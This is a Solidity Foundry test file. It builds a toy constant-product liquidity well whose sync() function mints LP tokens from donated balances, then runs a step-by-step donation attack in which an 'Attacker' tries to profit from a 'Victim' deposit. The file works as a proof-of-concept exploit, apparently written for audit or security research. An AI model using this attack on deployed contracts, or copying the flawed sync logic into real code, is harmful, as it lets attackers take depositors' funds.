// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract BasinCPWell {
    IERC20 public token0;
    IERC20 public token1;
    uint256 public reserve0;
    uint256 public reserve1;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    
    uint256 constant EXP_PRECISION = 1e12;
    
    constructor(address _t0, address _t1) { token0 = IERC20(_t0); token1 = IERC20(_t1); }
    function mint(address to, uint256 amt) internal { totalSupply += amt; balanceOf[to] += amt; }
    function burn(address from, uint256 amt) internal { totalSupply -= amt; balanceOf[from] -= amt; }
    function sqrt(uint256 x) internal pure returns (uint256 y) { if (x == 0) return 0; y = x; uint256 z = (x + 1) / 2; while (z < y) { y = z; z = (x / z + z) / 2; } }
    function calcLpSupply(uint256 r0, uint256 r1) internal pure returns (uint256) { return sqrt(r0 * r1 * EXP_PRECISION); }
    
    function addLiquidity(uint256 amt0, uint256 amt1, address to) external returns (uint256 lpOut) {
        token0.transferFrom(msg.sender, address(this), amt0);
        token1.transferFrom(msg.sender, address(this), amt1);
        reserve0 += amt0; reserve1 += amt1;
        lpOut = calcLpSupply(reserve0, reserve1) - totalSupply;
        mint(to, lpOut);
    }
    
    function removeLiquidity(uint256 lpAmt, address to) external returns (uint256 amt0, uint256 amt1) {
        amt0 = reserve0 * lpAmt / totalSupply;
        amt1 = reserve1 * lpAmt / totalSupply;
        burn(msg.sender, lpAmt);
        reserve0 -= amt0; reserve1 -= amt1;
        token0.transfer(to, amt0); token1.transfer(to, amt1);
    }
    
    // Basin sync(): mints LP from ACTUAL balances (including donations)
    function sync(address to) external returns (uint256 lpOut) {
        uint256 bal0 = token0.balanceOf(address(this));
        uint256 bal1 = token1.balanceOf(address(this));
        uint256 newSupply = calcLpSupply(bal0, bal1);
        if (newSupply > totalSupply) {
            lpOut = newSupply - totalSupply;
            mint(to, lpOut);
            reserve0 = bal0;
            reserve1 = bal1;
        }
    }
}

interface IERC20 {
    function transferFrom(address,address,uint256) external returns(bool);
    function transfer(address,uint256) external returns(bool);
    function balanceOf(address) external view returns(uint256);
    function approve(address,uint256) external returns(bool);
}

contract BasinSyncAttackTest is Test {
    BasinCPWell well;
    IERC20 t0; IERC20 t1;
    address A = address(0x666);
    address V = address(0x777);
    
    function setUp() public {
        t0 = IERC20(address(new ERC20Mock("A","A",18)));
        t1 = IERC20(address(new ERC20Mock("B","B",18)));
        ERC20Mock(address(t0)).mint(A, 1000e18); ERC20Mock(address(t1)).mint(A, 1000e18);
        ERC20Mock(address(t0)).mint(V, 1000e18); ERC20Mock(address(t1)).mint(V, 1000e18);
        well = new BasinCPWell(address(t0), address(t1));
        vm.label(A, "Attacker"); vm.label(V, "Victim");
    }
    
    function test_DonationViaSync() public {
        // Step 1: Attacker deposit 1 wei
        vm.startPrank(A);
        t0.approve(address(well), type(uint256).max);
        t1.approve(address(well), type(uint256).max);
        well.addLiquidity(1, 1, A);
        vm.stopPrank();
        emit log_named_uint("After dust: Attacker LP", well.balanceOf(A));
        
        // Step 2: Donate tokens directly, then sync()
        vm.startPrank(A);
        t0.transfer(address(well), 100e18);
        t1.transfer(address(well), 100e18);
        uint256 syncLP = well.sync(A);
        vm.stopPrank();
        emit log_named_uint("After sync: Total LP", well.totalSupply());
        emit log_named_uint("After sync: Attacker LP", well.balanceOf(A));
        
        // Step 3: Victim deposits
        vm.startPrank(V);
        t0.approve(address(well), type(uint256).max);
        t1.approve(address(well), type(uint256).max);
        uint256 vLP = well.addLiquidity(10e18, 10e18, V);
        vm.stopPrank();
        emit log_named_uint("Victim LP", vLP);
        emit log_named_uint("Attacker LP", well.balanceOf(A));
        
        // Step 4: Attacker removes - gets how much?
        vm.startPrank(A);
        (uint256 a0, uint256 a1) = well.removeLiquidity(well.balanceOf(A), A);
        vm.stopPrank();
        emit log_named_uint("Attacker removes token0", a0);
        emit log_named_uint("Attacker removes token1", a1);
        emit log_named_uint("Total donated", 100e18);
        emit log_string(a0 > 100e18 ? "PROFIT: Donated less than withdrawn" : "No profit - attack failed");
    }
}

contract ERC20Mock {
    string public name; string public symbol; uint8 public decimals;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    constructor(string memory n, string memory s, uint8 d) { name=n; symbol=s; decimals=d; }
    function mint(address to, uint256 amt) external { totalSupply+=amt; balanceOf[to]+=amt; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender]-=amt; balanceOf[to]+=amt; return true; }
    function approve(address spender, uint256 amt) external returns (bool) { allowance[msg.sender][spender]=amt; return true; }
    function transferFrom(address from, address to, uint256 amt) external returns (bool) { allowance[from][msg.sender]-=amt; balanceOf[from]-=amt; balanceOf[to]+=amt; return true; }
}
